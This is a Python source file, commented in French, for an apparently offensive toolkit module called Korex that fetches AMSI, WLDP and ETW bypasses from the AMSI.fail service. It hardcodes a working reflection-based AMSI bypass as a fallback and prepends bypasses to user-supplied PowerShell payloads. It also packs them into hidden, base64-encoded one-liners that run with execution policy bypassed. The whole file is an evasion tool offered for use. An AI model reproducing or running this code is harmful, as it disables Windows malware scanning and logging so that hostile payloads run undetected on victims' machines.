#!/usr/bin/env python3
# Korex - AMSI.fail Integration
# https://amsi.fail/
# Générateur de bypass AMSI en ligne

import os
import sys
import json
import base64
import requests
import subprocess
from typing import Dict, List, Optional, Tuple, Any
from urllib.parse import quote_plus

# Ajouter le chemin Korex
KOREX_PATH = "/usr/share/korex"
if os.path.exists(KOREX_PATH):
    sys.path.insert(0, KOREX_PATH)

try:
    from utils.ascii_art import print_success, print_error, print_info, print_warning
    from utils.helpers import get_timestamp, ensure_dir, random_string
    from utils.subprocess_wrapper import safe_subprocess
except ImportError:
    # Fallback
    def print_success(msg): print(f"✅ {msg}")
    def print_error(msg): print(f"❌ {msg}")
    def print_info(msg): print(f"ℹ️ {msg}")
    def print_warning(msg): print(f"⚠️ {msg}")
    def get_timestamp(): 
        from datetime import datetime
        return datetime.now().strftime("%Y%m%d_%H%M%S")
    def ensure_dir(path): 
        os.makedirs(path, exist_ok=True)
        return path
    def random_string(l=8): 
        import random, string
        return ''.join(random.choices(string.ascii_letters + string.digits, k=l))

class AmsiFailAPI:
    """
    Intégration avec AMSI.fail
    Génère des bypass AMSI, WLDP, et ETW
    """
    
    def __init__(self):
        """Initialise l'API AMSI.fail"""
        self.name = "AMSI.fail"
        self.description = "Générateur de bypass AMSI/WLDP/ETW"
        
        # URLs de l'API
        self.base_url = "https://amsi.fail"
        self.api_urls = {
            "amsi": f"{self.base_url}/amsi",
            "wldp": f"{self.base_url}/wldp",
            "etw": f"{self.base_url}/etw",
            "combined": f"{self.base_url}/combined"
        }
        
        # Configuration
        self.config_dir = "/etc/korex/amsifail"
        self.data_dir = "/usr/share/korex/data/amsifail"
        self.cache_dir = f"{self.data_dir}/cache"
        
        # Cache des bypass générés
        self.cache = {}
        self.stats = {
            "total_generated": 0,
            "amsi_bypass": 0,
            "wldp_bypass": 0,
            "etw_bypass": 0,
            "combined": 0
        }
        
        # Créer les répertoires
        ensure_dir(self.config_dir)
        ensure_dir(self.data_dir)
        ensure_dir(self.cache_dir)
        
        # Charger le cache si existe
        self._load_cache()
    
    def _load_cache(self):
        """Charge le cache des bypass précédents"""
        cache_file = f"{self.cache_dir}/cache.json"
        if os.path.exists(cache_file):
            try:
                with open(cache_file, 'r') as f:
                    data = json.load(f)
                    self.cache = data.get('bypasses', {})
                    self.stats = data.get('stats', self.stats)
            except:
                pass
    
    def _save_cache(self):
        """Sauvegarde le cache"""
        cache_file = f"{self.cache_dir}/cache.json"
        try:
            with open(cache_file, 'w') as f:
                json.dump({
                    'bypasses': self.cache,
                    'stats': self.stats,
                    'last_updated': get_timestamp()
                }, f, indent=2)
        except:
            pass
    
    def _make_request(self, url: str, params: Optional[Dict] = None) -> Optional[str]:
        """
        Effectue une requête à l'API AMSI.fail
        
        Args:
            url: URL complète
            params: Paramètres de la requête
            
        Returns:
            Optional[str]: Réponse texte ou None
        """
        try:
            headers = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
            }
            
            if params:
                response = requests.get(url, params=params, headers=headers, timeout=10)
            else:
                response = requests.get(url, headers=headers, timeout=10)
            
            if response.status_code == 200:
                return response.text
            else:
                print_warning(f"AMSI.fail retourne {response.status_code}")
                return None
                
        except requests.exceptions.ConnectionError:
            print_warning("Impossible de se connecter à AMSI.fail")
            return None
        except requests.exceptions.Timeout:
            print_warning("Timeout connexion AMSI.fail")
            return None
        except Exception as e:
            print_error(f"Erreur requête: {e}")
            return None
    
    def generate_amsi_bypass(self, 
                             technique: str = "reflection",
                             obfuscate: bool = True,
                             format: str = "powershell") -> Optional[str]:
        """
        Génère un bypass AMSI
        
        Args:
            technique: Technique de bypass
                - reflection: Reflection (classique)
                - patching: Memory patching
                - registry: Registry modification
                - all: Toutes les techniques
            obfuscate: Activer l'obfuscation
            format: Format de sortie (powershell, csharp, vbscript)
            
        Returns:
            Optional[str]: Code du bypass
        """
        print_info(f"Génération bypass AMSI (technique: {technique})...")
        
        # Vérifier le cache
        cache_key = f"amsi_{technique}_{obfuscate}_{format}"
        if cache_key in self.cache:
            print_success("Bypass récupéré du cache")
            return self.cache[cache_key]
        
        try:
            # Construire les paramètres
            params = {
                'format': format,
                'technique': technique
            }
            
            if obfuscate:
                params['obfuscate'] = 'true'
            
            # Requête à l'API
            response = self._make_request(self.api_urls["amsi"], params)
            
            if response:
                self.cache[cache_key] = response
                self.stats["amsi_bypass"] += 1
                self.stats["total_generated"] += 1
                self._save_cache()
                
                print_success(f"Bypass AMSI généré ({len(response)} caractères)")
                return response
            else:
                # Fallback: bypass classique par réflexion
                fallback = self._get_fallback_amsi()
                self.cache[cache_key] = fallback
                return fallback
                
        except Exception as e:
            print_error(f"Erreur génération: {e}")
            return self._get_fallback_amsi()
    
    def _get_fallback_amsi(self) -> str:
        """Retourne un bypass AMSI de secours"""
        return """
# AMSI Bypass - Fallback
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
"""
    
    def generate_wldp_bypass(self, format: str = "powershell") -> Optional[str]:
        """
        Génère un bypass WLDP (Windows Lockdown Policy)
        
        Args:
            format: Format de sortie (powershell, csharp)
            
        Returns:
            Optional[str]: Code du bypass
        """
        print_info("Génération bypass WLDP...")
        
        cache_key = f"wldp_{format}"
        if cache_key in self.cache:
            return self.cache[cache_key]
        
        params = {'format': format}
        response = self._make_request(self.api_urls["wldp"], params)
        
        if response:
            self.cache[cache_key] = response
            self.stats["wldp_bypass"] += 1
            self.stats["total_generated"] += 1
            self._save_cache()
            return response
        
        return None
    
    def generate_etw_bypass(self, format: str = "powershell") -> Optional[str]:
        """
        Génère un bypass ETW (Event Tracing for Windows)
        
        Args:
            format: Format de sortie (powershell, csharp)
            
        Returns:
            Optional[str]: Code du bypass
        """
        print_info("Génération bypass ETW...")
        
        cache_key = f"etw_{format}"
        if cache_key in self.cache:
            return self.cache[cache_key]
        
        params = {'format': format}
        response = self._make_request(self.api_urls["etw"], params)
        
        if response:
            self.cache[cache_key] = response
            self.stats["etw_bypass"] += 1
            self.stats["total_generated"] += 1
            self._save_cache()
            return response
        
        return None
    
    def generate_combined(self, 
                          include_amsi: bool = True,
                          include_wldp: bool = True,
                          include_etw: bool = True,
                          format: str = "powershell") -> Optional[str]:
        """
        Génère un bypass combiné (AMSI + WLDP + ETW)
        
        Args:
            include_amsi: Inclure bypass AMSI
            include_wldp: Inclure bypass WLDP
            include_etw: Inclure bypass ETW
            format: Format de sortie
            
        Returns:
            Optional[str]: Code combiné
        """
        print_info("Génération bypass combiné...")
        
        cache_key = f"combined_{include_amsi}_{include_wldp}_{include_etw}_{format}"
        if cache_key in self.cache:
            return self.cache[cache_key]
        
        params = {
            'format': format,
            'amsi': str(include_amsi).lower(),
            'wldp': str(include_wldp).lower(),
            'etw': str(include_etw).lower()
        }
        
        response = self._make_request(self.api_urls["combined"], params)
        
        if response:
            self.cache[cache_key] = response
            self.stats["combined"] += 1
            self.stats["total_generated"] += 1
            self._save_cache()
            return response
        
        return None
    
    def generate_payload_with_bypass(self, 
                                      payload: str,
                                      technique: str = "reflection") -> str:
        """
        Ajoute un bypass AMSI à un payload PowerShell
        
        Args:
            payload: Payload PowerShell original
            technique: Technique de bypass
            
        Returns:
            str: Payload avec bypass
        """
        bypass = self.generate_amsi_bypass(technique)
        
        if bypass:
            return f"{bypass}\n\n{payload}"
        else:
            return payload
    
    def encode_command(self, command: str) -> str:
        """
        Encode une commande PowerShell en base64
        
        Args:
            command: Commande à encoder
            
        Returns:
            str: Commande encodée
        """
        # Encodage UTF-16LE pour PowerShell
        command_bytes = command.encode('utf-16le')
        return base64.b64encode(command_bytes).decode('ascii')
    
    def generate_one_liner(self, 
                           payload: str,
                           with_bypass: bool = True) -> str:
        """
        Génère une commande one-liner
        
        Args:
            payload: Payload à exécuter
            with_bypass: Inclure un bypass
            
        Returns:
            str: Commande one-liner
        """
        if with_bypass:
            full_payload = self.generate_payload_with_bypass(payload)
        else:
            full_payload = payload
        
        # Encoder en base64
        encoded = self.encode_command(full_payload)
        
        return f"powershell -NoP -NonI -W Hidden -Exec Bypass -Enc {encoded}"
    
    def get_stats(self) -> Dict:
        """Retourne les statistiques d'utilisation"""
        return self.stats
    
    def clear_cache(self):
        """Vide le cache"""
        self.cache = {}
        self._save_cache()
        print_success("Cache vidé")
    
    def test_bypass(self, bypass_code: str) -> bool:
        """
        Teste un bypass (simulation)
        
        Args:
            bypass_code: Code à tester
            
        Returns:
            bool: True si le bypass semble valide
        """
        # Vérifications simples
        checks = [
            'amsi' in bypass_code.lower(),
            'Amsi' in bypass_code,
            'InitFailed' in bypass_code,
            'SetValue' in bypass_code,
            'NonPublic' in bypass_code
        ]
        
        score = sum(checks)
        
        if score >= 3:
            print_success(f"Bypass valide (score: {score}/5)")
            return True
        else:
            print_warning(f"Bypass peut être invalide (score: {score}/5)")
            return False
    
    def display_menu(self):
        """Affiche le menu interactif"""
        print_info("""
╔═══════════════════════════════════════════════╗
║               AMSI.FAIL GENERATOR             ║
╠═══════════════════════════════════════════════╣
║                                               ║
║  [1] Générer bypass AMSI                      ║
║  [2] Générer bypass WLDP                      ║
║  [3] Générer bypass ETW                       ║
║  [4] Générer bypass combiné                   ║
║  [5] Ajouter bypass à un payload              ║
║  [6] Générer one-liner                        ║
║  [7] Voir les statistiques                    ║
║  [8] Vider le cache                           ║
║  [9] Quitter                                  ║
║                                               ║
╚═══════════════════════════════════════════════╝
        """)
        
        choice = input("Choix: ").strip()
        
        if choice == "1":
            print_info("Techniques disponibles: reflection, patching, registry, all")
            tech = input("Technique [reflection]: ").strip() or "reflection"
            bypass = self.generate_amsi_bypass(tech)
            if bypass:
                print("\n" + "="*60)
                print(bypass)
                print("="*60)
        
        elif choice == "2":
            bypass = self.generate_wldp_bypass()
            if bypass:
                print("\n" + "="*60)
                print(bypass)
                print("="*60)
        
        elif choice == "3":
            bypass = self.generate_etw_bypass()
            if bypass:
                print("\n" + "="*60)
                print(bypass)
                print("="*60)
        
        elif choice == "4":
            bypass = self.generate_combined()
            if bypass:
                print("\n" + "="*60)
                print(bypass)
                print("="*60)
        
        elif choice == "5":
            payload = input("Entrez votre payload: ").strip()
            if payload:
                result = self.generate_payload_with_bypass(payload)
                print("\n" + "="*60)
                print(result)
                print("="*60)
        
        elif choice == "6":
            payload = input("Entrez votre payload: ").strip()
            if payload:
                result = self.generate_one_liner(payload)
                print("\n" + "="*60)
                print(result)
                print("="*60)
        
        elif choice == "7":
            stats = self.get_stats()
            print_info("\nStatistiques:")
            for key, value in stats.items():
                print(f"  {key}: {value}")
        
        elif choice == "8":
            self.clear_cache()


# Point d'entrée pour test
if __name__ == "__main__":
    amsi = AmsiFailAPI()
    amsi.display_menu()